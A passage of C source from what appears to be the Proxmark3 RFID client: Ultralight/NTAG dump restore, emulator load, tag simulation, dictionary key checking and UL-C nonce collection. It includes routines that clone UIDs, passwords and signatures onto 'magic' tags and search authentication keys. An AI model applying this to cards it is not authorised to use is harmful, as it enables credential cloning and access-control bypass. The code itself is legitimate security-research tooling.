                  "hf mfu restore -f myfile -k AABBCCDD -ser   -> special write, use key, write dump pwd, ...\n"
                  "hf mfu restore -f myfile -k 00112233445566778899AABBCCDDEEFF -> UL-C / UL-AES, use key\n"
                  "\n"
                  "Note: Restoring a NTAG/UL dump to a UMC will likely result in incorrect PWD and PACK\n"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_str1("f", "file", "<fn>", "Specify a filename for dump file"),
        arg_str0("k", "key", "<hex>", "key for authentication ( UL-C/UL-AES 16 bytes, EV1/NTAG 4 bytes )"),
        arg_lit0("l", NULL, "swap entered key's endianness"),
        arg_lit0("s", NULL, "enable special write UID -MAGIC TAG ONLY-"),
        arg_lit0("e", NULL, "enable special write version/signature -MAGIC NTAG 21* ONLY-"),
        arg_lit0("r", NULL, "use password found in dumpfile to configure tag. Requires " _YELLOW_("'-e'") " parameter to work"),
        arg_lit0("v", "verbose", "verbose output"),
        arg_lit0("z", "dense", "dense dump output style"),
        arg_lit0(NULL, "schann", "use secure channel. Must have key"),
        arg_lit0(NULL, "force", "ignore that the tag is smaller or another type"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, false);

    int fnlen = 0;
    char filename[FILE_PATH_SIZE] = {0};
    CLIParamStrToBuf(arg_get_str(ctx, 1), (uint8_t *)filename, FILE_PATH_SIZE, &fnlen);

    int ak_len = 0;
    uint8_t authenticationkey[16] = {0x00};
    uint8_t *auth_key_ptr = authenticationkey;
    CLIGetHexWithReturn(ctx, 2, authenticationkey, &ak_len);

    bool swap_endian = arg_get_lit(ctx, 3);
    bool write_special = arg_get_lit(ctx, 4);
    bool write_extra = arg_get_lit(ctx, 5);
    bool read_key = arg_get_lit(ctx, 6);
    bool verbose = arg_get_lit(ctx, 7);
    bool dense_output = (g_session.dense_output || arg_get_lit(ctx, 8));
    bool use_schann = arg_get_lit(ctx, 9);
    bool force = arg_get_lit(ctx, 10);
    CLIParserFree(ctx);

    bool has_key = false;
    if (ak_len > 0) {
        if (ak_len != 4 && ak_len != 16) {
            PrintAndLogEx(ERR, "Wrong key length. expected 4 or 16, got %d", ak_len);
            return PM3_EINVARG;
        } else {
            has_key = true;
        }
    }

    if (use_schann && has_key == false) {
        PrintAndLogEx(WARNING, "Secure channel must be called with key");
        return PM3_EINVARG;
    }

    if (fnlen == 0) {
        char *fptr = mfu_generate_filename("hf-mfu-", "-dump.bin");
        if (fptr != NULL) {
            strncpy(filename, fptr, sizeof(filename) - 1);
        } else {
            snprintf(filename, sizeof(filename), "dumpdata.bin");
        }
        free(fptr);
    }

    // read dump file
    uint8_t *dump = NULL;
    size_t bytes_read = 0;
    int res = pm3_load_dump(filename, (void **)&dump, &bytes_read, (MFU_MAX_BYTES + MFU_DUMP_PREFIX_LENGTH));
    if (res != PM3_SUCCESS) {
        return res;
    }

    if (bytes_read < MFU_DUMP_PREFIX_LENGTH) {
        PrintAndLogEx(ERR, "Error, dump file is too small");
        free(dump);
        return PM3_ESOFT;
    }

    res = convert_mfu_dump_format(&dump, &bytes_read, verbose);
    if (res != PM3_SUCCESS) {
        PrintAndLogEx(FAILED, "Failed convert on load to new Ultralight/NTAG format");
        free(dump);
        return res;
    }

    mfu_dump_t *mem = (mfu_dump_t *)dump;
    uint8_t pages = (bytes_read - MFU_DUMP_PREFIX_LENGTH) / MFU_BLOCK_SIZE;

    if (pages - 1 != mem->pages) {
        PrintAndLogEx(ERR, "Error, invalid dump, wrong page count");
        PrintAndLogEx(INFO, " %u  vs mempg %u", pages - 1,  mem->pages);
        free(dump);
        return PM3_ESOFT;
    }

    uint8_t version[8] = {0};
    uint64_t tagtype = mfu_get_type(version, 3);
    if (tagtype == MFU_TT_UL_ERROR) {
        free(dump);
        return PM3_ESOFT;
    }

    bool is_ulaes = ((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES);
    bool is_fm11nt082c = ((tagtype & MFU_TT_FM11NT082C) == MFU_TT_FM11NT082C);

    if ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C) {
        if ((has_key == true) && (ak_len != 16)) {
            PrintAndLogEx(ERR, "UL-C key must be 16 bytes");
            free(dump);
            return PM3_EINVARG;
        }
        if (write_extra == true) {
            PrintAndLogEx(ERR, "Option -e incompatible with your UL-C card");
            free(dump);
            return PM3_EINVARG;
        }
    } else if ((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES) {
        if ((has_key == true) && (ak_len != 16)) {
            PrintAndLogEx(ERR, "UL-AES key must be 16 bytes");
            free(dump);
            return PM3_EINVARG;
        }
        if (write_extra == true) {
            PrintAndLogEx(ERR, "Option -e incompatible with your UL-AEScard");
            free(dump);
            return PM3_EINVARG;
        }
    } else {
        if ((has_key == true) && (ak_len == 16)) {
            PrintAndLogEx(ERR, "UL PWD must be 4 bytes");
            free(dump);
            return PM3_EINVARG;
        }
    }

    if (is_fm11nt082c && write_extra) {
        PrintAndLogEx(ERR, "Option -e incompatible with your FM11NT082C card");
        free(dump);
        return PM3_EINVARG;
    }

    PrintAndLogEx(INFO, "Restoring " _YELLOW_("%s")" to card", filename);

    mfu_print_dump(mem, pages, 0, dense_output);

    // Swap endianness
    if (swap_endian) {
        if (ak_len == 16) {
            if (((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C)) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 8);
            } else if (((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 16);
            }
        } else if (ak_len == 4) {
            auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 4);
        }
    }

    mful_writeblock_t packetw = {
        .keytype = 0,
        .keylen = 0,
        .use_schann = use_schann,
    };
    if (has_key) {
        if ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C) {
            packetw.keytype = 1; // UL_C auth
            packetw.keylen = 16;
        } else if ((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES) {
            packetw.keytype = 3; // UL_AES auth
            packetw.keylen = 16;
        } else {
            packetw.keytype = 2; // UL_EV1/NTAG auth
            packetw.keylen = 4;
        }
        memcpy(packetw.key, auth_key_ptr, ak_len);

        if (mfu_test_key(tagtype, packetw.key, use_schann) == false) {
            free(dump);
            return PM3_ESOFT;
        }
    }

    // write version, signature, pack
    // only magic NTAG cards
    if (write_extra) {

#define MFU_NTAG_SPECIAL_PWD        0xF0
#define MFU_NTAG_SPECIAL_PACK       0xF1
#define MFU_NTAG_SPECIAL_VERSION    0xFA
#define MFU_NTAG_SPECIAL_SIGNATURE  0xF2
        // pwd
        if (has_key || read_key) {

            memcpy(packetw.data,  auth_key_ptr, 4);
            if (read_key) {
                // try reading key from dump and use.
                memcpy(packetw.data, mem->data + (bytes_read - MFU_DUMP_PREFIX_LENGTH - 8), 4);
            }
            packetw.block_no = MFU_NTAG_SPECIAL_PWD;

            PrintAndLogEx(INFO, "special PWD     block written 0x%X - %s", MFU_NTAG_SPECIAL_PWD, sprint_hex(packetw.data, 4));
            clearCommandBuffer();
            SendCommandNG(CMD_HF_MIFAREU_WRITEBL, (uint8_t *)&packetw, sizeof(packetw));
            wait4response(CMD_HF_MIFAREU_WRITEBL, MFU_NTAG_SPECIAL_PWD);

            // copy the new key
            packetw.keytype = 2;
            packetw.keylen = 4;
            memcpy(packetw.key, packetw.data, 4);

            // only magic tags have taken it
            if (mfu_test_key(tagtype, packetw.key, use_schann) == false) {
                free(dump);
                return PM3_ESOFT;
            }
        }

        // pack
        memcpy(packetw.data, mem->data + (bytes_read - MFU_DUMP_PREFIX_LENGTH - 4), 2);
        packetw.data[2] = 0;
        packetw.data[3] = 0;
        packetw.block_no = MFU_NTAG_SPECIAL_PACK;
        PrintAndLogEx(INFO, "special PACK    block written 0x%X - %s", MFU_NTAG_SPECIAL_PACK, sprint_hex(packetw.data, 4));
        clearCommandBuffer();
        SendCommandNG(CMD_HF_MIFAREU_WRITEBL, (uint8_t *)&packetw, sizeof(packetw));
        wait4response(CMD_HF_MIFAREU_WRITEBL, MFU_NTAG_SPECIAL_PACK);

        // Signature
        for (uint8_t s = MFU_NTAG_SPECIAL_SIGNATURE, i = 0; s < MFU_NTAG_SPECIAL_SIGNATURE + 8; s++, i += 4) {
            memcpy(packetw.data, mem->signature + i, 4);
            packetw.block_no = s;
            PrintAndLogEx(INFO, "special SIG     block written 0x%X - %s", s, sprint_hex(packetw.data, 4));
            clearCommandBuffer();
            SendCommandNG(CMD_HF_MIFAREU_WRITEBL, (uint8_t *)&packetw, sizeof(packetw));
            wait4response(CMD_HF_MIFAREU_WRITEBL, s);
        }

        // Version
        for (uint8_t s = MFU_NTAG_SPECIAL_VERSION, i = 0; s < MFU_NTAG_SPECIAL_VERSION + 2; s++, i += 4) {
            memcpy(packetw.data, mem->version + i, 4);
            packetw.block_no = s;
            PrintAndLogEx(INFO, "special VERSION block written 0x%X - %s", s, sprint_hex(packetw.data, 4));
            clearCommandBuffer();
            SendCommandNG(CMD_HF_MIFAREU_WRITEBL, (uint8_t *)&packetw, sizeof(packetw));
            wait4response(CMD_HF_MIFAREU_WRITEBL, s);
        }
    }

    uint16_t tag_pages = 0;
    for (size_t i = 1; i < ARRAYLEN(UL_TYPES_ARRAY); i++) {
        if ((tagtype & UL_TYPES_ARRAY[i]) == UL_TYPES_ARRAY[i]) {
            tag_pages = UL_MEMORY_ARRAY[i] + 1;
            break;
        }
    }

    // a plain dump has no version bytes, but it's the same type if it has as many pages as the tag.
    // The table has no real number for unlisted types
    if ((mem->version[6] == 0) && (pages == tag_pages) && ((tagtype & (MFU_TT_NTAG | MFU_TT_UL_EV1)) == 0)) {
        memcpy(mem->version, version, sizeof(mem->version));
    }

    // end of the user memory in the dump and on the tag, they can differ
    uint8_t lock_page = mfu_get_lock_page(mem->version);
    uint8_t dump_end = mfu_get_user_end(mem->version, pages);
    uint8_t tag_end = mfu_get_user_end(version, tag_pages);

    const bool no_version = (mem->version[6] == 0);
    const bool is_ulc_dump = no_version && (pages == MAX_ULC_BLOCKS + 1 || pages == MFU_ULC_KEY0_PAGE);
    const bool is_st25tn_dump = no_version && (pages == MAX_ST25TN01K + 1);

    // partial dump of a tag without version bytes
    if (dump_end == 0 && no_version && version[6] == 0 && pages < tag_pages) {
        dump_end = tag_end;
    }

    // same product, version and size. The vendor and the capacitance don't matter
    bool same_type = (mem->version[2] == version[2]) && (memcmp(mem->version + 4, version + 4, 3) == 0);
    if (is_ulc_dump) {
        same_type = ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C);
    } else if (no_version) {
        same_type = (version[6] == 0) && (pages == tag_pages);
    }

    // a magic tag can be another type than it tells, and have more memory
    if (tagtype & (MFU_TT_MAGIC | MFU_TT_MAGIC_2)) {
        force = true;
    }

    // a write to page 0x30 can kill an ST25TN for good
    if (tagtype & (MFU_TT_ST25TN512 | MFU_TT_ST25TN01K)) {
        force = false;
    }

    PrintAndLogEx(INFO, "Restoring data blocks.");
    PrintAndLogEx(INFO, "." NOLF);
    // write all other data
    // Skip block 0,1,2,3 (only magic tags can write to them)
    // Skip last 5 blocks usually is configuration
    uint8_t first_page = 4;
    uint8_t last_page = (pages > 5) ? pages - 5 : 0;

    if (is_ulaes) {
        // UL-AES user memory stops before the lock, config and key pages
        first_page = MFU_AES_USER_FIRST;
        last_page = MFU_AES_USER_LAST + 1;
        if (pages < last_page) {
            last_page = pages;
        }
    } else if (is_fm11nt082c) {
        last_page = MFU_FM11NT082C_USER_LAST + 1;
        if (pages < last_page) {
            last_page = pages;
        }
    } else if (dump_end) {
        last_page = MIN(dump_end, pages);
    }

    uint8_t dump_last_page = last_page;
    if (tag_end && (force == false)) {
        last_page = MIN(tag_end, last_page);
    }

    for (uint8_t b = first_page; b < last_page; b++) {

        //Send write Block
        memcpy(packetw.data, mem->data + (b * 4), 4);
        packetw.block_no = b;
        clearCommandBuffer();
        SendCommandNG(CMD_HF_MIFAREU_WRITEBL, (uint8_t *)&packetw, sizeof(packetw));
        wait4response(CMD_HF_MIFAREU_WRITEBL, b);
        PrintAndLogEx(NORMAL, "." NOLF);
        fflush(stdout);
    }
    PrintAndLogEx(NORMAL, "");

    if (last_page < dump_last_page) {
        PrintAndLogEx(WARNING, "Dump is bigger than the tag, pages 0x%02X..0x%02X not restored", last_page, dump_last_page - 1);
    }

    // write special data last
    if (write_special) {

        PrintAndLogEx(INFO, "Restoring configuration blocks");

        PrintAndLogEx(INFO, "Authentication with keytype[%i] = %s\n", packetw.keytype, sprint_hex(packetw.key, packetw.keylen));

#if defined ICOPYX
        // otp, uid, lock, dynlockbits, cfg0, cfg1, pwd, pack
        uint8_t blocks[] = {3, 0, 1, 2, pages - 5, pages - 4, pages - 3, pages - 2, pages - 1};
#else
        // otp, uid, lock, dynlockbits, cfg0, cfg1
        uint8_t blocks[] = {3, 0, 1, 2, pages - 5, pages - 4, pages - 3};
#endif
        // otp, uid, lock, cfg0, cfg1.
        // RFU pages (0x2B, 0x2C) and the key lock bits (0x2D) are left alone, they are one way
        uint8_t ulaes_blocks[] = {3, 0, 1, 2, MFU_AES_LOCK_PAGE, MFU_AES_CFG0_PAGE, MFU_AES_CFG1_PAGE};

        // otp, uid, lock. Config pages are left alone, AUTH0 and dyn lock are one way
        uint8_t fm11nt082c_blocks[] = {3, 0, 1, 2};

        // otp, uid, lock, dynlockbits, cfg0, cfg1. PWD and PACK read as zeros
        uint8_t ntag_blocks[] = {3, 0, 1, 2, lock_page, lock_page + 1, lock_page + 2};

        // otp, uid, lock, AUTH1, AUTH0, lock. The last ones can lock AUTH0 / AUTH1
        // The counter is one way, and only a part of the key would be written
        uint8_t ulc_blocks[] = {3, 0, 1, 2, 0x2B, 0x2A, 0x28};
        uint8_t *pblocks = blocks;
        uint8_t blockcnt = ARRAYLEN(blocks);
        if (is_ulaes) {
            pblocks = ulaes_blocks;
            blockcnt = ARRAYLEN(ulaes_blocks);
        } else if (is_fm11nt082c) {
            pblocks = fm11nt082c_blocks;
            blockcnt = ARRAYLEN(fm11nt082c_blocks);
        } else if (lock_page) {
            pblocks = ntag_blocks;
            blockcnt = ARRAYLEN(ntag_blocks);
        } else if (is_ulc_dump) {
            pblocks = ulc_blocks;
            blockcnt = ARRAYLEN(ulc_blocks);
        }

        // otp and lock are one way, and the CC of a NTAG has its size
        if ((same_type == false) && (force == false)) {
            PrintAndLogEx(WARNING, "Dump does not match the tag, special blocks not restored");
            blockcnt = 0;
        } else if (is_st25tn_dump) {
            // only otp, uid and lock, not the kill password and page
            blockcnt = 4;
        }

        // A magic tag sends the BCC from its memory, nobody can select it if that is wrong.
        // NTAG I2C has another layout, without BCC
        const uint8_t *d = mem->data;
        bool bad_bcc = (d[3] != (0x88 ^ d[0] ^ d[1] ^ d[2])) || (d[8] != (d[4] ^ d[5] ^ d[6] ^ d[7]));
        bad_bcc = bad_bcc && (tagtype & (MFU_TT_MAGIC | MFU_TT_MAGIC_2));
        if (bad_bcc) {
            PrintAndLogEx(WARNING, "No BCC in the dump, uid and lock bytes not restored");
        }

        // It is also wrong between block 1 write and block 2 write, ignore that
        hf14a_config_t config;
        res = hf14a_getconfig(&config);
        if (res != PM3_SUCCESS) {
            free(dump);
            return res;
        }
        int8_t oldconfig_bcc = config.forcebcc;
        config.forcebcc = 2;
        hf14a_setconfig(&config, false);

        bool failed[3] = {false};
        for (uint8_t i = 0; i < blockcnt; i++) {
            uint8_t b = pblocks[i];
            // not in a partial dump
            if (b >= pages || (bad_bcc && b < 3)) {
                continue;
            }
            memcpy(packetw.data, mem->data + (b * 4), 4);
            packetw.block_no = b;
            clearCommandBuffer();
            SendCommandNG(CMD_HF_MIFAREU_WRITEBL, (uint8_t *)&packetw, sizeof(packetw));
            bool ok = wait4response(CMD_HF_MIFAREU_WRITEBL, b);
            if (b < ARRAYLEN(failed)) {
                failed[b] = (ok == false);
            }
            if (ok) {
                PrintAndLogEx(INFO, "special block written " _YELLOW_("%u") " - %s", b, sprint_hex(packetw.data, 4));
            }
        }

        // restore BCC config
        config.forcebcc = oldconfig_bcc;
        hf14a_setconfig(&config, false);

        // only one of UID part 2 and BCC1 was written
        if ((failed[1] != failed[2]) && (tagtype & (MFU_TT_MAGIC | MFU_TT_MAGIC_2))) {
            uint8_t b = (failed[1]) ? 1 : 2;
            PrintAndLogEx(HINT, "Hint: If the tag can't be selected now, repair it with");
            PrintAndLogEx(HINT, "      `" _YELLOW_("hf 14a config --bcc ignore") "`");
            PrintAndLogEx(HINT, "      `" _YELLOW_("hf mfu wrbl -b %u -d %s") "`", b, sprint_hex_inrow(mem->data + (b * 4), 4));
            PrintAndLogEx(HINT, "      `" _YELLOW_("hf 14a config --bcc std") "`");
        }
    }

    DropField();
    free(dump);

    if (is_ulaes) {
        PrintAndLogEx(INFO, "Key pages 0x%02X..0x%02X not restored", MFU_AES_KEY0_PAGE, MAX_UL_AES);
        PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu setkey -k <16 hex bytes>") "` to restore the AES keys");
    }

    if (is_fm11nt082c) {
        PrintAndLogEx(INFO, "Config pages 0x%02X..0x%02X not restored", MFU_FM11NT082C_USER_LAST + 1, MAX_FM11NT082C);
    }

    if (lock_page) {
        // lock bytes, cfg0 and cfg1 are special blocks
        uint8_t rest_page = lock_page + ((write_special) ? 3 : 0);
        if (rest_page < pages) {
            PrintAndLogEx(INFO, "Config pages 0x%02X..0x%02X not restored", rest_page, pages - 1);
        }
    }

    if (is_st25tn_dump) {
        PrintAndLogEx(INFO, "Config pages 0x2C..0x%02X not restored", pages - 1);
    }

    if (is_ulc_dump && write_special) {
        PrintAndLogEx(INFO, "Counter page 0x29 and key pages 0x2C..0x2F not restored");
    } else if (is_ulc_dump) {
        PrintAndLogEx(INFO, "Config pages 0x28..0x2F not restored");
        PrintAndLogEx(HINT, "Hint: Set the key with `" _YELLOW_("hf mfu setkey") "` before you restore the config with `" _YELLOW_("-s") "`");
    }

    PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu dump --ns") "` to verify");
    PrintAndLogEx(INFO, "Done!");
    return PM3_SUCCESS;
}
//
//  Load emulator with dump file
//
static int CmdHF14AMfUeLoad(const char *Cmd) {

    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu eload",
                  "Load emulator memory with data from ( bin/eml/json ) dump file\n",
                  "hf mfu eload -f hf-mfu-04010203040506.bin\n"
                  "hf mfu eload -f hf-mfu-04010203040506.bin -q 57   -> load 57 blocks from myfile"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_str1("f", "file", "<fn>", "Specify a filename for dump file"),
        arg_int0("q", "qty", "<dec>", "Number of blocks to load from eml file"),
        arg_lit0("v", "verbose", "verbose output"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, false);
    CLIParserFree(ctx);

    size_t nc_len = strlen(Cmd) + 6;
    char *nc = calloc(nc_len, 1);
    if (nc == NULL) {
        return CmdHF14AMfELoad(Cmd);
    }

    snprintf(nc, nc_len, "%s --ul", Cmd);
    int res = CmdHF14AMfELoad(nc);
    free(nc);
    if (res != PM3_SUCCESS) {
        return res;
    }

    PrintAndLogEx(HINT, "Hint: Use `" _YELLOW_("hf mfu sim -t 7") "` to simulate an Amiibo.");
    PrintAndLogEx(INFO, "Done!");
    return res;
}

//
//  Simulate tag
//
static int CmdHF14AMfUSim(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu sim",
                  "Simulate MIFARE Ultralight family type based upon\n"
                  "ISO/IEC 14443 type A tag with 4,7 or 10 byte UID\n"
                  "from emulator memory.  See `hf mfu eload` first. \n"
                  "The UID from emulator memory will be used if not specified.\n"
                  "See `hf 14a sim -h` to see available types. You want 2, 7, 13 or 14 usually.",
                  "hf mfu sim -t 2 --uid 11223344556677        -> MIFARE Ultralight\n"
                  "hf mfu sim -t 7 --uid 11223344556677 -n 5   -> MFU EV1 / NTAG 215 Amiibo\n"
                  "hf mfu sim -t 7                             -> MFU EV1 / NTAG 215 Amiibo\n"
                  "hf mfu sim -t 13                            -> MIFARE Ultralight C\n"
                  "hf mfu sim -t 14                            -> MIFARE Ultralight AES\n"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_int1("t", "type", "<1..14> ", "Simulation type to use"),
        arg_str0("u", "uid", "<hex>", "<4|7|10> hex bytes UID"),
        arg_int0("n", "num", "<dec>", "Exit simulation after <numreads> blocks. 0 = infinite"),
        arg_lit0("v", "verbose", "Verbose output"),
        arg_str0(NULL, "1a1", "<hex>", "<8|16> hex bytes ULC/ULAES Auth reply step1: ek(RndB)"),
        arg_str0(NULL, "1a2", "<hex>", "<8|16> hex bytes ULC/ULAES Auth reply step2: ek(RndA')"),
        arg_lit0(NULL, "1a2-mirror", "Mirror ek(RndA) from step1 reply into step2 reply"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, false);
    CLIParserFree(ctx);
    return CmdHF14ASim(Cmd);
}


//-------------------------------------------------------------------------------
// Ultralight C & AES helpers
//-------------------------------------------------------------------------------

static int mfu_3pass_load_keys(uint8_t **pkeyBlock, uint32_t *pkeycnt, const char *filename, int fnlen, uint8_t keysize) {
    // Handle Keys
    *pkeycnt = 0;
    *pkeyBlock = NULL;
    uint8_t *p;
    // Handle user supplied dictionary file
    if (fnlen > 0) {
        uint32_t loaded_numKeys = 0;
        uint8_t *keyBlock_tmp = NULL;
        int res = loadFileDICTIONARY_safe(filename, (void **) &keyBlock_tmp, keysize, &loaded_numKeys);
        if (res != PM3_SUCCESS || loaded_numKeys == 0 || keyBlock_tmp == NULL) {
            PrintAndLogEx(FAILED, "An error occurred while loading the dictionary!");
            free(keyBlock_tmp);
            free(*pkeyBlock);
            return PM3_EFILE;
        } else {
            p = realloc(*pkeyBlock, (*pkeycnt + loaded_numKeys) * keysize);
            if (p == NULL) {
                PrintAndLogEx(WARNING, "Failed to allocate memory");
                free(keyBlock_tmp);
                free(*pkeyBlock);
                return PM3_EMALLOC;
            }
            *pkeyBlock = p;
            memcpy(*pkeyBlock + *pkeycnt * keysize, keyBlock_tmp, loaded_numKeys * keysize);
            *pkeycnt += loaded_numKeys;
            free(keyBlock_tmp);
        }
    }
    return PM3_SUCCESS;
}

static int mfu_3pass_check_keys(uint8_t key_index, uint8_t firstChunk, uint8_t lastChunk,
                                uint32_t nkeys, int segment, uint8_t *ref_key, bool xor_ref_key, uint8_t *keyBlock,
                                bool verbose, bool quiet, uint32_t *auths, uint32_t *ms, bool check_answer, bool use_fastread0) {
    // send keychunk
    clearCommandBuffer();

    mful_3passchk_t payload = {
        .key_index = key_index,
        .firstchunk = firstChunk,
        .lastchunk = lastChunk,
        .xor_ref_key = xor_ref_key,
        .segment = segment != -1 ? segment : 4,
        .check_answer = check_answer,
        .use_fastread0 = use_fastread0,
        .nkeys = nkeys
    };
    uint8_t keysize = segment != -1 ? MIFAREU3P_KEY_SIZE / 4 : MIFAREU3P_KEY_SIZE;
    memcpy(payload.ref_key, ref_key, MIFAREU3P_KEY_SIZE);
    if (nkeys * keysize > (uint32_t)(g_conn.max_cmd_data_size - MIFAREU3P_CHKKEY_HEADER)) {
        PrintAndLogEx(ERR, "Key chunk size exceeds payload size");
        return PM3_ESOFT;
    }
    memcpy(payload.data, keyBlock, nkeys * keysize);

    clearCommandBuffer();
    SendCommandNG(CMD_HF_MIFAREU3P_CHKKEY, (uint8_t *)&payload, MIFAREU3P_CHKKEY_HEADER + nkeys * keysize);

    PacketResponseNG resp;

    uint32_t timeout = 0;
    while (WaitForResponseTimeout(CMD_HF_MIFAREU3P_CHKKEY, &resp, 2000) == false) {

        while (kbd_enter_pressed()) {
            SendCommandNG(CMD_BREAK_LOOP, NULL, 0);
            PrintAndLogEx(INFO, "aborted via keyboard!");
            return PM3_EOPABORTED;
        }

        if (quiet == false) {
            PrintAndLogEx((timeout) ? NORMAL : INFO, "." NOLF);
            fflush(stdout);
        }

        timeout++;

        // max timeout for one chunk of 85keys, 60*3sec = 180seconds
        // s70 with 40*2 keys to check, 80*85 = 6800 auth.
        // takes about 97s, still some margin before abort
        // timeout = 180 => ~360s @ Mifare Classic 1k @ ~2300 keys in dict
        // ~2300 keys @ Mifare Classic 1k => ~620s
        if (timeout > 60 * 12) {
            PrintAndLogEx(WARNING, "\nNo response from Proxmark3. Aborting...");
            return PM3_ETIMEOUT;
        }
    }

    if (timeout && (quiet == false)) {
        PrintAndLogEx(NORMAL, "");
    }
    // time to convert the returned data.
    if (resp.length != sizeof(mful_3passchk_resp_t)) {
        return (resp.status != PM3_SUCCESS) ? resp.status : PM3_ESOFT;
    }
    const mful_3passchk_resp_t *rpayload = (const mful_3passchk_resp_t *) resp.data.asBytes;

    if (auths != NULL) {
        *auths += rpayload->auths;
    }
    if (ms != NULL) {
        *ms += rpayload->ticks;
    }

    if (resp.status == PM3_SUCCESS) {
        PrintAndLogEx(NORMAL, "");
        PrintAndLogEx(SUCCESS, "Target key " _GREEN_("%1u") " -- found valid key [ " _GREEN_("%s") " ]",
                      key_index,
                      sprint_hex_inrow(rpayload->key, MIFAREU3P_KEY_SIZE)
                     );
    }
    return resp.status;
}

//-------------------------------------------------------------------------------
// Ultralight C Methods
//-------------------------------------------------------------------------------

static int stat_ulc_nonces(uint16_t num_sampled_nonces, uint64_t *nonces) {
    for (uint16_t i = 0; i < num_sampled_nonces; i++) {
        PrintAndLogEx(DEBUG, "Encrypted nonce: %016" PRIx64 "\n", nonces[i]);
    }

    // Count nonce frequencies
    typedef struct {
        uint64_t nonce;
        uint32_t count;
    } nonce_count_t;

    nonce_count_t *counts = calloc(num_sampled_nonces, sizeof(nonce_count_t));
    if (counts == NULL) {
        PrintAndLogEx(WARNING, "Failed to allocate memory for counts");
        return PM3_EMALLOC;
    }
    uint32_t unique_count = 0;
    uint32_t recurring_count = 0;

    for (uint32_t i = 0; i < num_sampled_nonces; i++) {
        bool found = false;
        for (uint32_t j = 0; j < unique_count; j++) {
            if (counts[j].nonce == nonces[i]) {
                if (counts[j].count == 1) {
                    recurring_count++;
                }
                counts[j].count++;
                found = true;
                break;
            }
        }
        if (!found && unique_count < num_sampled_nonces) {
            counts[unique_count].nonce = nonces[i];
            counts[unique_count].count = 1;
            unique_count++;
        }
    }

    // Sort by count (descending)
    for (uint32_t i = 0; i < unique_count - 1; i++) {
        for (uint32_t j = i + 1; j < unique_count; j++) {
            if (counts[j].count > counts[i].count) {
                nonce_count_t temp = counts[i];
                counts[i] = counts[j];
                counts[j] = temp;
            }
        }
    }

    // Show top N
    uint8_t topn = 10;
    uint32_t show_count = recurring_count < topn ? recurring_count : topn;
    if (counts[0].count == 1) {
        if (unique_count > 1) {
            PrintAndLogEx(INFO, "All %u collected nonces are unique.", num_sampled_nonces);
        }
        free(counts);
        return PM3_SUCCESS;
    }
    PrintAndLogEx(INFO, "Top %u most common nonces:", show_count);
    for (uint32_t i = 0; i < show_count; i++) {
        PrintAndLogEx(INFO, "  %016" PRIx64 " ( count: %u )", BSWAP_64(counts[i].nonce), counts[i].count);
    }
    free(counts);
    return PM3_SUCCESS;
}

// Ultralight C Authentication
//
static int CmdHF14AMfUCAuth(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu cauth",
                  "Tests 3DES key on Mifare Ultralight-C tag.\n"
                  "If key is not specified, a set of known defaults will be tried.",
                  "hf mfu cauth\n"
                  "hf mfu cauth --key 000102030405060708090a0b0c0d0e0f"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_str0(NULL, "key", "<hex>", "Authentication key ( 16 bytes in hex )"),
        arg_lit0("l", NULL, "Swap entered key's endianness"),
        arg_lit0("k", NULL, "Keep field on at the end ( only if a key is provided )"),
        arg_int0("r", "retries", "<n>", "Number of retries with provided key ( def: 0 )"),
        arg_lit0("n", "nocheck", "Skip checking tag answer correctness ( only if a key is provided )"),
        arg_lit0("0", "read0", "Use fast READ0 ( skip anticol )"),
        arg_lit0(NULL, "noauth", "Skip authentication ( when collecting nonces )"),
        arg_lit0(NULL, "reset", "Reset field between each attempt"),
        arg_lit0(NULL, "collect", "Collect nonces and show top 10"),
        arg_strx0(NULL, "pair", "<ERndB:ERndARndBp>", "Nonce pair ( option can be provided up to 10 times )"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);

    int ak_len = 0;
    uint8_t authenticationkey[16] = {0x00};
    uint8_t *auth_key_ptr = authenticationkey;
    CLIGetHexWithReturn(ctx, 1, authenticationkey, &ak_len);
    bool swap_endian = arg_get_lit(ctx, 2);
    bool keep_field_on = arg_get_lit(ctx, 3);
    int retries = arg_get_int_def(ctx, 4, 0);
    bool check_answer = !arg_get_lit(ctx, 5);
    bool use_fastread0 = arg_get_lit(ctx, 6);
    bool skip_auth = arg_get_lit(ctx, 7);
    bool reset_field = arg_get_lit(ctx, 8);
    bool collect_nonces = arg_get_lit(ctx, 9);
    int available_pairs = 0;
    int pairs_bytecount = 0;
    uint8_t pairs[(8 + 16) * 10] = {0};
    CLIGetHexWithReturn(ctx, 10, pairs, &pairs_bytecount);
    CLIParserFree(ctx);
    available_pairs = pairs_bytecount / (8 + 16);
    if (available_pairs * (8 + 16) != pairs_bytecount) {
        PrintAndLogEx(WARNING, "Invalid nonce pairs provided, byte count does not match expected size");
        return PM3_EINVARG;
    }
    if (available_pairs > 10) {
        PrintAndLogEx(WARNING, "Too many nonce pairs provided");
        return PM3_EINVARG;
    }

    if (ak_len != 16 && ak_len != 0) {
        PrintAndLogEx(WARNING, "ERROR: Key is incorrect length");
        return PM3_EINVARG;
    }
    if (retries < 0 || retries > 10000) {
        PrintAndLogEx(ERR, "Invalid retries ( must be 0..10000 )");
        return PM3_EINVARG;
    }
